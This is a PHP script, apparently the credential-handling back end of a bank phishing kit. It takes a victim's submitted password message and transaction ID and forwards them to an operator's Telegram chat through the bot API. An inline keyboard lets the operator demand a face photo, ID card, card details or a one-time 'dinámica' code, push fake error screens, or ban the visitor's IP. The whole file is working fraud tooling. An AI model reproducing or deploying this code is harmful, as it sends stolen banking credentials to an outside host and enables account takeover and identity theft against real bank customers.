<?php

header('Content-Type: application/json');

// Crear archivo de log para debugging
$logFile = __DIR__ . '/../../log_clave.txt';
$log = function($msg) use ($logFile) {
    file_put_contents($logFile, date('Y-m-d H:i:s') . " | " . $msg . "\n", FILE_APPEND);
};

$log("=== INICIO procesar_clave.php ===");

// Leer raw input
$rawInput = file_get_contents('php://input');
$log("Raw input length: " . strlen($rawInput));

// Cargar config local de este banco
$configLocal = require __DIR__ . '/../../config.php';
$log("Config local cargado");

// Si config local está vacío, usar config global
$config = $configLocal;
if (empty($config['bot_token']) || empty($config['chat_id'])) {
    $log("Config local vacío, buscando config global...");
    $globalPath = __DIR__ . '/../../../config.php';
    $log("Ruta global: " . $globalPath);
    
    if (file_exists($globalPath)) {
        $config = require $globalPath;
        $log("Config global cargado exitosamente");
    } else {
        $log("ERROR: Config global no existe en: " . $globalPath);
    }
}

// Recibir datos (soporta FormData y JSON)
$input = null;
$contentType = $_SERVER['CONTENT_TYPE'] ?? '';

if (strpos($contentType, 'application/json') !== false) {
    $input = json_decode($rawInput, true);
    $log("Procesando como JSON");
} else {
    // FormData - usar $_POST
    $input = [
        'message' => $_POST['message'] ?? '',
        'transactionId' => $_POST['transactionId'] ?? ''
    ];
    $log("Procesando como FormData");
}

$log("Input keys: " . json_encode(array_keys($input ?? [])));

// Validar datos obligatorios
if (!$input || empty($input['transactionId'])) {
    $log("ERROR: Datos incompletos o sin transactionId");
    echo json_encode(['status' => 'error', 'message' => 'Datos incompletos']);
    exit;
}

$transactionId = $input['transactionId'];

// Registro de IP para baneo: DESACTIVADO.
$mensaje = $input['message'] ?? '';

// Si no hay mensaje, construirlo desde los datos
if (empty($mensaje)) {
    $log("ERROR: No hay mensaje");
    echo json_encode(['status' => 'error', 'message' => 'Sin mensaje']);
    exit;
}

// Teclado de opciones
$keyboard = [
    'inline_keyboard' => [
        [
            ['text' => "Cara", 'callback_data' => "error:{$transactionId}"],
            ['text' => "Cedula", 'callback_data' => "cedula:{$transactionId}"]
        ],
        [
            ['text' => "Tarjeta", 'callback_data' => "tarjeta:{$transactionId}"],
            ['text' => "Dinamica", 'callback_data' => "pedir_dinamica:{$transactionId}"]
        ],
        [
            ['text' => "Error Logo", 'callback_data' => "error_logo:{$transactionId}"],
            ['text' => "Cajero", 'callback_data' => "error_cajero:{$transactionId}"]
        ],
        [
            ['text' => "Finalizar", 'callback_data' => "confirm_finalizar:{$transactionId}"]
        ]
    ,
                [
                    ['text' => "❌ BANEAR IP", 'callback_data' => "ban_ip:{$transactionId}"]
                ]]
];

// Preparar datos para Telegram
$data = [
    'chat_id' => $config['chat_id'],
    'text' => $mensaje,
    'parse_mode' => 'HTML',
    'reply_markup' => json_encode($keyboard)
];

// Envío a Telegram
$log("Iniciando envío a Telegram...");
$ch = curl_init("https://api.telegram.org/bot{$config['bot_token']}/sendMessage");
curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
curl_setopt($ch, CURLOPT_POST, true);
curl_setopt($ch, CURLOPT_POSTFIELDS, json_encode($data));
curl_setopt($ch, CURLOPT_HTTPHEADER, ['Content-Type: application/json']);
curl_setopt($ch, CURLOPT_TIMEOUT, 30);

$response = curl_exec($ch);
$httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);
$curlError = curl_error($ch);
curl_close($ch);

$log("Response HTTP code: $httpCode");
$log("Curl error: " . ($curlError ?: 'ninguno'));
$log("Response: " . substr($response, 0, 200));

$result = json_decode($response, true);

if ($httpCode === 200 && !empty($result['ok'])) {
    $messageId = $result['result']['message_id'];
    $log("Envío exitoso! MessageId: $messageId");
    
    echo json_encode([
        'status' => 'success',
        'messageId' => $messageId
    ]);
} else {
    $log("ERROR: HTTP code $httpCode, result ok: " . ($result['ok'] ? 'true' : 'false'));
    echo json_encode(['status' => 'error', 'message' => 'Error en respuesta de Telegram']);
}

$log("=== FIN procesar_clave.php ===\n");
?>